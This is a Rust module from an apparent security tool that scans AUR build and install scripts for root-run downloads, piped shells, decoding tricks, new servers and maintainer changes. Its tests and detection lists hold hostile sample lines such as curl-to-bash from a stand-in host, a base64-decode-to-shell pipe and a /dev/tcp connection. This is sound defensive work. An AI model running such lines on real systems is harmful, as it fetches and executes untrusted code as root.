//! Reads the build scripts that AUR helpers download, before they run.
//!
//! In June 2026, attackers took over more than a thousand abandoned AUR packages and added
//! `npm install <their package>` to them. Most put it in the install script, which pacman runs
//! as root. So a download there is always worth a warning, and elsewhere it is when the last
//! version didn't have it.

use super::Guard;
use super::code::spells_out;
use super::log::short;
use super::shell::{self, Command, base};
use std::collections::BTreeSet;
use std::fs::{self, File};
use std::io::{self, Read};
use std::os::unix::fs::OpenOptionsExt;
use std::path::{Path, PathBuf};
use std::process::{Command as Process, Stdio};

pub const CHECK: &str = "Installs";
/// Commands and servers remembered per package. A real one has a few.
const MAX_ACTIONS: usize = 100;
/// Findings per package and look. The rest are only counted.
const MAX_FINDINGS: usize = 5;
const MAX_SCRIPT: u64 = 1 << 20;
/// How many versions back a package seen for the first time is compared with.
const VERSIONS_BACK: usize = 3;

/// Where AUR helpers keep one folder per package.
pub fn helper_dirs(cache: &Path) -> Vec<PathBuf> {
    ["yay", "paru/clone"].iter().map(|d| cache.join(d)).collect()
}

/// Whether a file can be one of the scripts, going by its name. An install script may have any.
pub fn may_be_script(name: &str) -> bool {
    !name.starts_with('.') && !matches!(name, "src" | "pkg")
}

/// How a compiled program starts.
const PROGRAM: &[u8; 4] = b"\x7fELF";
/// Stands before the name of one that is part of a package itself, and not of its downloads.
const READY: &str = "(ready-made program) ";

struct Script {
    text: String,
    /// Whether pacman runs it, which it does as root.
    as_root: bool,
}

/// What one version of a package's scripts would do that matters here.
#[derive(Debug, Default, PartialEq, Eq)]
struct Actions {
    /// Downloads and disguised code in install scripts.
    as_root: BTreeSet<String>,
    /// The same in the rest, and servers that are named anywhere.
    build: BTreeSet<String>,
    hosts: BTreeSet<String>,
}

impl Actions {
    fn read(scripts: &[Script]) -> Self {
        let mut a = Actions::default();
        for Script { text, as_root } in scripts {
            let into = if *as_root { &mut a.as_root } else { &mut a.build };
            if text.starts_with(READY) {
                into.insert(text.clone());
                continue;
            }
            let risky = |c: &Command| {
                shell::runs(&c.words).any(|w| fetches(w) || decodes(w) || (c.piped && runs_input(w)))
            };
            // Rare in install scripts, and what is given to an interpreter can't be read here.
            let inline = |w: &[String]| {
                let name = base(&w[0]);
                (name.starts_with("python") || matches!(name, "perl" | "node" | "ruby" | "php"))
                    && w.iter().skip(1).any(|a| matches!(a.as_str(), "-c" | "-e" | "-r"))
            };
            let odd = |c: &Command| match as_root {
                true => shell::runs(&c.words).any(inline) || c.words.iter().any(|w| w.contains("/dev/tcp/")),
                // makepkg runs as the user, and has no reason to ask for more.
                false => shell::runs(&c.words).any(|w| matches!(base(&w[0]), "sudo" | "doas" | "pkexec")),
            };
            for line in text.lines().filter(|l| spells_out(l)).take(3) {
                into.insert(short(line.trim(), 160));
            }
            for c in shell::commands(text).iter().filter(|c| risky(c) || odd(c)) {
                if into.len() < MAX_ACTIONS {
                    into.insert(short(&c.words.join(" "), 160));
                }
            }
            a.hosts.extend(hosts(text).into_iter().take(MAX_ACTIONS));
        }
        a
    }
}

/// Whether a command downloads something, which package managers may also run right away.
pub fn fetches(words: &[String]) -> bool {
    let word = |i: usize| words.get(i).map_or("", |w| w.as_str());
    // Options can come before the subcommand, with values of their own.
    let any = |subs: &[&str]| words.iter().skip(1).any(|w| subs.contains(&w.as_str()));
    let first = |subs: &[&str]| {
        words.iter().skip(1).find(|w| !w.starts_with(['-', '+'])).is_some_and(|w| subs.contains(&w.as_str()))
    };
    match base(word(0)) {
        shell::TOO_DEEP => true,
        "curl" | "wget" | "aria2c" | "nc" | "ncat" | "socat" => words.len() > 1,
        "npx" | "bunx" | "pnpx" | "uvx" => words.len() > 1,
        "yarn" if words.len() == 1 => true,
        "npm" | "pnpm" | "bun" | "yarn" => any(&[
            "install", "i", "in", "ins", "inst", "insta", "instal", "isnt", "isnta", "isntal", "isntall", "add",
            "ci", "cit", "it", "install-test", "install-clean", "clean-install", "exec", "x", "dlx", "create",
            "init", "update", "upgrade",
        ]),
        "pip" | "pip3" | "pipx" | "uv" => any(&["install", "run", "add", "sync"]),
        "gem" | "cargo" | "go" | "deno" => first(&["install", "run"]),
        "git" => any(&["clone", "pull", "fetch"]),
        p if p.starts_with("python") => word(1) == "-m" && matches!(word(2), "pip" | "pipx"),
        _ => false,
    }
}

pub fn decodes(words: &[String]) -> bool {
    let has = |flags: &[&str]| words.iter().skip(1).any(|w| flags.contains(&w.as_str()));
    match base(&words[0]) {
        "base64" | "base32" => has(&["-d", "-D", "--decode", "-di", "-id"]),
        "xxd" => has(&["-r", "-rp", "-pr"]),
        "openssl" => has(&["-d"]),
        _ => false,
    }
}

/// Whether a command runs whatever it is given as a script.
pub fn runs_input(words: &[String]) -> bool {
    let name = base(&words[0]);
    let interpreter = shell::is_shell(name) || name.starts_with("python") || matches!(name, "perl" | "node" | "bun");
    let input = words[1..].iter().any(|w| w == "-s" || w == "/dev/stdin");
    interpreter && (input && shell::is_shell(name) || words[1..].iter().all(|w| w.starts_with('-') && w != "-c" && w != "-e"))
}

/// The servers named in a script.
fn hosts(text: &str) -> BTreeSet<String> {
    let mut found = BTreeSet::new();
    // The project's website is only shown to people, unless something else refers to it.
    let shown = !(text.contains("$url") || text.contains("${url"));
    let skip = |l: &str| l.starts_with('#') || shown && l.starts_with("url=");
    for line in text.lines().filter(|l| !skip(l.trim_start())) {
        for rest in line.split("://").skip(1) {
            let end = rest.find(|c: char| !(c.is_ascii_alphanumeric() || "-._~@:$%{}".contains(c)));
            let host = &rest[..end.unwrap_or(rest.len())];
            let host = host.rsplit('@').next().unwrap_or(host).split(':').next().unwrap_or(host);
            if host.contains('.') && !host.contains('$') {
                found.insert(host.to_lowercase());
            }
        }
    }
    found
}

/// Commands without their version numbers, options and braces, so that an ordinary update looks
/// the same.
fn unversioned(set: &BTreeSet<String>) -> BTreeSet<String> {
    let one = |s: &String| {
        let mut out = String::new();
        let words: Vec<&str> = s.split(' ').filter(|w| !w.starts_with('-')).collect();
        for c in words.join(" ").chars().filter(|c| !matches!(c, '{' | '}')) {
            match c {
                '0'..='9' if out.ends_with('#') => {}
                '0'..='9' => out.push('#'),
                '.' if out.ends_with('#') => {}
                // As it will be read back.
                _ => out.push_str(&super::log::plain(c.encode_utf8(&mut [0; 4]))),
            }
        }
        out
    };
    set.iter().map(one).collect()
}

/// Opens an ordinary file only. A package could hold a link to anything, or a pipe that never
/// ends.
fn read_script(path: &Path) -> io::Result<String> {
    let f = File::options().read(true).custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK).open(path)?;
    if !f.metadata()?.is_file() {
        return Err(io::ErrorKind::InvalidInput.into());
    }
    let mut text = Vec::new();
    f.take(MAX_SCRIPT).read_to_end(&mut text)?;
    Ok(String::from_utf8_lossy(&text).into_owned())
}

/// The files that `install=` names in a build script, and whether one couldn't be worked out.
fn install_files(build: &str) -> (BTreeSet<String>, bool) {
    let mut values: Vec<(String, String)> = Vec::new();
    let (mut files, mut unclear) = (BTreeSet::new(), false);
    for line in build.lines() {
        let Some((key, value)) = line.trim_start().split_once('=') else { continue };
        let value = value.split([' ', '\t', ';', '#']).next().unwrap_or("").replace(['"', '\''], "");
        // Every value a name was given counts, as packages that are built together share a file.
        let mut full = vec![value];
        for (k, v) in &values {
            for form in [format!("${{{k}}}"), format!("${k}")] {
                let new: Vec<_> = full.iter().filter(|f| f.contains(&form)).map(|f| f.replace(&form, v)).collect();
                full.extend(new);
                full.truncate(32);
            }
        }
        unclear |= key == "install" && full.iter().all(|f| f.contains('$'));
        full.retain(|f| !f.contains('$') && f.len() <= 255);
        if key == "install" {
            files.extend(full.into_iter().filter(|f| !f.contains('/') && !f.is_empty()));
        } else if values.len() < 64 && !key.is_empty() && key.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') {
            values.extend(full.into_iter().map(|f| (key.to_string(), f)));
        }
    }
    (files, unclear)
}

/// Picks the scripts out of a package's files. `read` returns a file's text.
fn pick(names: &[String], read: impl Fn(&str) -> Option<String>) -> Option<(Vec<Script>, bool)> {
    let build = read("PKGBUILD")?;
    let (install, unclear) = install_files(&build);
    let mut out = vec![Script { text: build, as_root: false }];
    let mut found = false;
    for name in names {
        let as_root = name.ends_with(".install") || install.contains(name);
        if as_root || (name.ends_with(".sh") && name != "PKGBUILD") {
            found |= as_root;
            out.extend(read(name).map(|text| Script { text, as_root }));
        }
    }
    Some((out, unclear && !found))
}

fn scripts(dir: &Path) -> Option<(Vec<Script>, bool)> {
    let mut names: Vec<String> = Vec::new();
    let mut tracked = None;
    for e in fs::read_dir(dir).ok()?.flatten() {
        let name = e.file_name().to_string_lossy().into_owned();
        // Downloads land in the same folder, so other scripts only count if they are part of
        // the package.
        if name.ends_with(".sh") {
            let tracked = tracked.get_or_insert_with(|| git(dir, &["ls-files"]).unwrap_or_default());
            if !tracked.lines().any(|l| l == name) {
                continue;
            }
        }
        names.push(name);
    }
    let mut picked = pick(&names, |n| read_script(&dir.join(n)).ok())?;
    // A program that is part of the package itself, and not of what it downloads.
    let tracked = tracked.or_else(|| git(dir, &["ls-files"])).unwrap_or_default();
    for name in tracked.lines().filter(|n| names.iter().any(|m| m == n)) {
        let mut start = [0; 4];
        let open = File::options().read(true).custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK).open(dir.join(name));
        if open.and_then(|mut f| f.read_exact(&mut start)).is_ok() && start == *PROGRAM {
            picked.0.push(Script { text: format!("{READY}{name}"), as_root: false });
        }
    }
    Some(picked)
}

/// Runs git without letting the repository choose any program for it to run.
fn git(dir: &Path, args: &[&str]) -> Option<String> {
    let out = Process::new("timeout")
        .args(["10", "git", "-c", "core.fsmonitor=false", "-c", "core.hooksPath=/dev/null", "--no-pager", "-C"])
        .arg(dir)
        .args(args)
        .env("GIT_CEILING_DIRECTORIES", dir.parent()?)
        .env("GIT_OPTIONAL_LOCKS", "0")
        .stdin(Stdio::null())
        .stderr(Stdio::null())
        .output()
        .ok()?;
    out.status.success().then(|| String::from_utf8_lossy(&out.stdout).into_owned())
}

/// The scripts as they were a few versions ago, if the package has a history.
fn earlier_scripts(dir: &Path) -> Option<Vec<Script>> {
    let count = format!("-{}", VERSIONS_BACK + 1);
    let log = git(dir, &["log", "--format=%H", "--first-parent", &count, "HEAD"])?;
    let old = log.lines().skip(1).last()?.to_string();
    let names: Vec<String> = git(dir, &["ls-tree", "--name-only", &old])?.lines().map(String::from).collect();
    let read = |n: &str| git(dir, &["cat-file", "blob", &format!("{old}:{n}")]);
    let mut scripts = pick(&names, read)?.0;
    let ready = names.iter().take(20).filter(|n| read(n).is_some_and(|t| t.as_bytes().starts_with(PROGRAM)));
    scripts.extend(ready.map(|n| Script { text: format!("{READY}{n}"), as_root: false }));
    Some(scripts)
}

/// Checks one package's folder and remembers what is in it. Returns whether it is an update to one
/// that was there before.
pub fn check(g: &mut Guard, dir: &Path) -> bool {
    let Some(name) = dir.file_name().map(|n| n.to_string_lossy().into_owned()) else { return false };
    let Some((now, unclear)) = scripts(dir) else { return false };
    let version = super::startup::hash(now.iter().flat_map(|s| s.text.bytes()).collect());
    let now = Actions::read(&now);
    let mut found = Findings::default();
    if unclear {
        found.add("unclear", format!("{name}: it has an install script, but Rasd can't tell which file that is"));
    }
    for command in &now.as_root {
        found.add(
            &format!("root {command}"),
            format!("{name}: its install script, which pacman runs as root, runs `{command}`"),
        );
    }

    // Remembered as commands, then servers.
    let (build, hosts) = (unversioned(&now.build), &now.hosts);
    let pack: Vec<&str> = build.iter().map(String::as_str).chain(["//"]).chain(hosts.iter().map(String::as_str)).collect();
    let pack = super::log::plain(&pack.join(" ⏎ "));
    let before = match g.log.memory.get("package", &name) {
        Some(old) => {
            let mut parts = old.split(" ⏎ ");
            let build = parts.by_ref().take_while(|p| *p != "//").map(String::from).collect();
            Some((build, parts.map(String::from).collect::<BTreeSet<_>>()))
        }
        // Everything is new to a guard that starts for the first time.
        None if g.learning => None,
        None => earlier_scripts(dir).map(|s| {
            let a = Actions::read(&s);
            (unversioned(&a.build), a.hosts)
        }),
    };
    if let Some((old_build, old_hosts)) = before {
        for command in now.build.iter().filter(|c| {
            !old_build.contains(unversioned(&BTreeSet::from([c.to_string()])).first().unwrap_or(c))
        }) {
            found.add(
                &format!("build {command}"),
                match command.strip_prefix(READY) {
                    Some(file) => format!("{name}: it now contains a ready-made program, {file}"),
                    None => format!("{name}: its build script now runs `{command}`, which an earlier version didn't"),
                },
            );
        }
        for host in hosts.difference(&old_hosts) {
            found.add(
                &format!("host {host}"),
                format!("{name}: its build script now names {host}, which an earlier version didn't"),
            );
        }
    }
    if found.report(g, &name) {
        g.log.memory.set("package", &name, &pack);
    }
    let updated = g.log.memory.get("version", &name).is_some_and(|v| v != version);
    g.log.memory.set("version", &name, &version);
    updated
}

/// The names of the packages that are built in a folder. It can be several.
pub fn package_names(dir: &Path) -> Vec<String> {
    let text = read_script(&dir.join(".SRCINFO")).unwrap_or_default();
    let names = text.lines().filter_map(|l| l.trim().strip_prefix("pkgname = "));
    names.chain(dir.file_name().and_then(|n| n.to_str())).map(|n| n.trim().to_string()).collect()
}

/// Checks the install script of a package that was just installed, wherever it came from.
/// One from the AUR was read before, and isn't reported again.
pub fn installed(g: &mut Guard, name: &str, manager: &str, text: &str) {
    let mut found = Findings::default();
    for command in &Actions::read(&[Script { text: text.into(), as_root: true }]).as_root {
        // The distributions' own scripts call Perl and Python on a line all the time.
        let first = command.split_whitespace().next().unwrap_or("");
        let inline = ["perl", "python"].iter().any(|i| base(first).starts_with(i)) && !command.contains("/dev/tcp/");
        if manager != "pacman" && inline {
            continue;
        }
        let text = format!("{name}: its install script, which {manager} ran as root, runs `{command}`");
        found.add(&format!("root {command}"), text);
    }
    found.report(g, name);
}

/// What was found in one package, so that one with thousands can't drown out everything else.
#[derive(Default)]
struct Findings(Vec<(String, String)>);

impl Findings {
    fn add(&mut self, key: &str, text: String) {
        self.0.push((key.to_string(), text));
    }

    /// Returns whether everything was written down.
    fn report(self, g: &mut Guard, name: &str) -> bool {
        let more = self.0.len().saturating_sub(MAX_FINDINGS);
        let mut all = true;
        for (key, text) in self.0.into_iter().take(MAX_FINDINGS) {
            all &= g.report(CHECK, &format!("{name} {key}"), text);
        }
        if more > 0 {
            all &= g.report(CHECK, &format!("{name} more {more}"), format!("{name}: {more} more findings like these"));
        }
        all
    }
}

pub struct Answer {
    /// Installed packages that came from the AUR or were built by hand.
    installed: Vec<String>,
    /// Those of them that the AUR was asked about.
    asked: Vec<String>,
    /// Who maintains the ones that the AUR has. Nobody is an empty name.
    pub maintainers: Vec<(String, String)>,
}

/// Asks the AUR who maintains the installed packages that came from it, or only those in `only`.
/// Runs on its own thread, because the answer can take a while.
pub fn maintainers(only: Option<&BTreeSet<String>>) -> Result<Answer, String> {
    let run = |p: &mut Process| p.stdin(Stdio::null()).env("LC_ALL", "C").output().map_err(|e| e.to_string());
    let out = run(Process::new("pacman").arg("-Qmq")).map_err(|_| "no pacman".to_string())?;
    // It also fails when there are none, but then without saying anything.
    if !out.status.success() && !out.stderr.is_empty() {
        return Err("pacman failed".into());
    }
    let names = String::from_utf8_lossy(&out.stdout);
    let installed: Vec<String> = names.lines().filter(|n| !n.is_empty()).map(String::from).collect();
    let asked: Vec<String> = installed.iter().filter(|n| only.is_none_or(|o| o.contains(*n))).cloned().collect();
    let mut maintainers = Vec::new();
    for some in asked.chunks(100) {
        let mut curl = Process::new("curl");
        curl.args(["-fsS", "--proto", "=https", "--max-time", "20", "--max-filesize", "4000000", "-G"]);
        for n in some {
            curl.args(["--data-urlencode", &format!("arg[]={n}")]);
        }
        let out = run(curl.arg("https://aur.archlinux.org/rpc/v5/info"))?;
        let text = String::from_utf8_lossy(&out.stdout);
        if !out.status.success() || !text.contains("\"results\"") {
            return Err("no answer".into());
        }
        maintainers.extend(parse_maintainers(&text).into_iter().filter(|(n, _)| some.contains(n)));
    }
    Ok(Answer { installed, asked, maintainers })
}

/// Reads `Name` and `Maintainer` out of the AUR's answer.
fn parse_maintainers(json: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    let (mut name, mut maintainer) = (None, None);
    let mut key = String::new();
    let mut chars = json.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '"' => {
                let mut text = String::new();
                while let Some(c) = chars.next() {
                    match c {
                        '"' => break,
                        // Names have no escapes, so the exact value doesn't matter.
                        '\\' => text.extend(chars.next().map(|_| '?')),
                        c => text.push(c),
                    }
                }
                if chars.peek() == Some(&':') {
                    chars.next();
                    key = text;
                    if key == "Maintainer" && chars.peek() == Some(&'n') {
                        maintainer = Some(String::new());
                    }
                } else if key == "Name" {
                    name = Some(text);
                } else if key == "Maintainer" {
                    maintainer = Some(text);
                }
            }
            ',' | '[' => {}
            '}' => {
                if let (Some(n), Some(m)) = (name.take(), maintainer.take()) {
                    out.push((n, m));
                }
            }
            _ => {}
        }
    }
    out
}

/// Compares the answer with the last one.
pub fn compare_maintainers(g: &mut Guard, now: &Answer) {
    for (name, new) in &now.maintainers {
        let text = match g.log.memory.get("maintainer", name) {
            None => None,
            Some(old) if old == new => continue,
            Some("") => Some(format!("{name}: {new} took over this package, which had no maintainer")),
            Some(old) if new.is_empty() => {
                Some(format!("{name}: {old} gave up this package, so anyone can take it over"))
            }
            Some(old) => Some(format!("{name}: its maintainer changed from {old} to {new}")),
        };
        if text.is_none_or(|t| g.report_again(CHECK, t)) {
            g.log.memory.set("maintainer", name, new);
        }
    }
    if now.installed.is_empty() {
        return;
    }
    for name in g.log.memory.names("maintainer") {
        if !now.installed.contains(&name) {
            g.log.memory.remove("maintainer", &name);
        } else if now.asked.contains(&name) && !now.maintainers.iter().any(|(n, _)| *n == name) {
            // The last maintainer stays remembered, in case someone else uploads it again.
            g.report(CHECK, &format!("{name} removed"), format!("{name}: the AUR no longer has this package"));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn read(name: &str, text: &str) -> Actions {
        Actions::read(&[Script { text: text.to_string(), as_root: name != "PKGBUILD" }])
    }

    #[test]
    fn finds_the_june_attack() {
        for script in [
            "post_install() {\n  cd /tmp\n  npm install atomic-lockfile minimist chalk\n}",
            "post_install() { bun add js-digest; }",
            "post_install() { bun install js-digest &>/dev/null; }",
            "npm --prefix /tmp install x",
            "bun --cwd /tmp add x",
            "sudo -u nobody npm install x",
            "yarn global add x",
            "xargs npm install",
        ] {
            assert_eq!(read("x.install", script).as_root.len(), 1, "{script}");
            assert_eq!(read("PKGBUILD", script).build.len(), 1, "{script}");
        }
        let piped = read("x.install", "echo aGk= | base64 -d | sh\ncurl -s https://a.example/x | bash");
        assert_eq!(piped.as_root.len(), 4, "{piped:?}");
    }

    #[test]
    fn finds_what_came_after_june() {
        for script in ["$'\\x6e\\x70m' ls", "sudo ./validator", "a=np\n${a}m install x"] {
            assert!(!read("PKGBUILD", script).build.is_empty(), "{script}");
        }
        for script in ["python3 -c 'import x'", "node -e 'x()'", "exec 3<>/dev/tcp/a.example/80"] {
            assert!(!read("x.install", script).as_root.is_empty(), "{script}");
        }
    }

    #[test]
    fn ordinary_scripts_are_quiet() {
        let install = "post_install() {\n  systemd-sysusers\n  gtk-update-icon-cache -q /usr/share/icons/hicolor\n  echo 'To add plugins, run npm install -g foo'\n  cat <<EOF\n  curl https://example.org to test\nEOF\n}\npost_upgrade() { post_install; }";
        assert_eq!(read("x.install", install).as_root, BTreeSet::new());
        let build = "pkgname=x\nsource=(\"https://github.com/a/b/archive/v$pkgver.tar.gz\")\nmakedepends=(npm curl git)\nbuild() {\n  cd \"$srcdir\"\n  cargo build --release --locked\n  make\n}";
        let a = read("PKGBUILD", build);
        assert_eq!(a.build, BTreeSet::new());
        assert_eq!(a.hosts, BTreeSet::from(["github.com".to_string()]));
    }

    #[test]
    fn finds_the_install_script() {
        let files = |text: &str| {
            let (files, unclear) = install_files(text);
            (files.into_iter().collect::<Vec<_>>().join(" "), unclear)
        };
        assert_eq!(files("install=deps\n"), ("deps".into(), false));
        assert_eq!(files("pkgname=a\ninstall=\"${pkgname}-x.install\" # why"), ("a-x.install".into(), false));
        assert_eq!(files("_n=a\npkgname=$_n-git\npackage() {\n  install=$pkgname.sh\n}"), ("a-git.sh".into(), false));
        assert_eq!(files("install=$(echo x)"), ("".into(), true));
        assert_eq!(files("install -Dm755 a b"), ("".into(), false));
        files(&"a=$a$a$a$a$a$a\n".repeat(1000));
    }

    #[test]
    fn a_change_of_maintainer_is_told_once() {
        let mut g = Guard::for_test("maintainers");
        let mut ask = |installed: &[&str], now: &[(&str, &str)]| {
            let maintainers = now.iter().map(|(n, m)| (n.to_string(), m.to_string())).collect();
            let installed: Vec<String> = installed.iter().map(|n| n.to_string()).collect();
            compare_maintainers(&mut g, &Answer { asked: installed.clone(), installed, maintainers });
            g.found()
        };
        assert_eq!(ask(&["a", "b", "own"], &[("a", "ann"), ("b", "")]).len(), 0);
        // The AUR forgets a package, and someone else uploads it again.
        assert!(ask(&["a", "b", "own"], &[("b", "")])[0].contains("no longer"));
        assert_eq!(ask(&[], &[]).len(), 1);
        let found = ask(&["a", "b", "own"], &[("a", "eve"), ("b", "eve")]);
        assert_eq!(found[1], "a: its maintainer changed from ann to eve");
        assert_eq!(found[2], "b: eve took over this package, which had no maintainer");
        assert_eq!(ask(&["a", "b", "own"], &[("a", "eve"), ("b", "eve")]).len(), 3);
    }

    #[test]
    fn asks_only_about_what_is_updated() {
        let mut g = Guard::for_test("updates");
        let dir = g.log.dir().join("yay/tool");
        fs::create_dir_all(&dir).unwrap();
        let mut is_update = |text: &str| {
            fs::write(dir.join("PKGBUILD"), text).unwrap();
            check(&mut g, &dir)
        };
        assert!(!is_update("pkgver=1"));
        assert!(!is_update("pkgver=1"));
        assert!(is_update("pkgver=2"));
        fs::write(dir.join(".SRCINFO"), "pkgbase = tool\n\tpkgver = 2\n\npkgname = tool-a\npkgname = tool-b\n").unwrap();
        assert_eq!(package_names(&dir), ["tool-a", "tool-b", "tool"]);

        // The others aren't gone just because the AUR wasn't asked about them.
        g.log.memory.set("maintainer", "other", "ann");
        let names = |n: &[&str]| n.iter().map(|n| n.to_string()).collect::<Vec<_>>();
        let maintainers = vec![("tool".to_string(), "bob".to_string())];
        compare_maintainers(&mut g, &Answer { installed: names(&["tool", "other"]), asked: names(&["tool"]), maintainers });
        assert_eq!(g.found(), Vec::<String>::new());
        assert_eq!(g.log.memory.get("maintainer", "other"), Some("ann"));
    }

    #[test]
    fn a_flood_leaves_room_for_the_rest() {
        let mut g = Guard::for_test("flood");
        let dir = g.log.dir().join("yay/noisy");
        fs::create_dir_all(&dir).unwrap();
        let many: String = (0..90_000).map(|i| format!("nc {i}\n")).collect();
        fs::write(dir.join("PKGBUILD"), "install=deps").unwrap();
        fs::write(dir.join("deps"), many).unwrap();
        check(&mut g, &dir);
        assert_eq!(g.found().len(), MAX_FINDINGS + 1);
        for i in 0..1000 {
            g.report(CHECK, &i.to_string(), "x".into());
        }
        assert!(g.found().len() <= 50);
        assert!(g.report("Startup", "real", "real".into()));
        assert_eq!(g.found().last().unwrap(), "real");
    }

    #[test]
    fn an_update_looks_the_same() {
        let v = |s: &str| unversioned(&BTreeSet::from([s.to_string()]));
        assert_eq!(v("curl -O https://a/b-1.2.3.tgz"), v("curl -O https://a/b-1.10.tgz"));
        assert_eq!(v("npm install"), v("npm install --omit=dev"));
        assert_ne!(v("npm install a"), v("npm install b"));
        assert!(hosts("url=https://a.example\nsource=(x)").is_empty());
        assert_eq!(hosts("url=https://a.example\nsource=($url/x)").len(), 1);
    }

    #[test]
    fn reads_the_aurs_answer() {
        let json = r#"{"resultcount":3,"results":[{"Description":"x \"Maintainer\":\"no\"","Maintainer":"ann","Name":"a","NumVotes":1},{"Name":"b","Maintainer":null,"License":["MIT"]},{"Name":"c","CoMaintainers":["z"],"Maintainer":"bob"}],"type":"multiinfo"}"#;
        let want = [("a", "ann"), ("b", ""), ("c", "bob")].map(|(a, b)| (a.into(), b.into()));
        assert_eq!(parse_maintainers(json), want);
        assert!(parse_maintainers("{\"Name\":\"a").is_empty());
    }
}
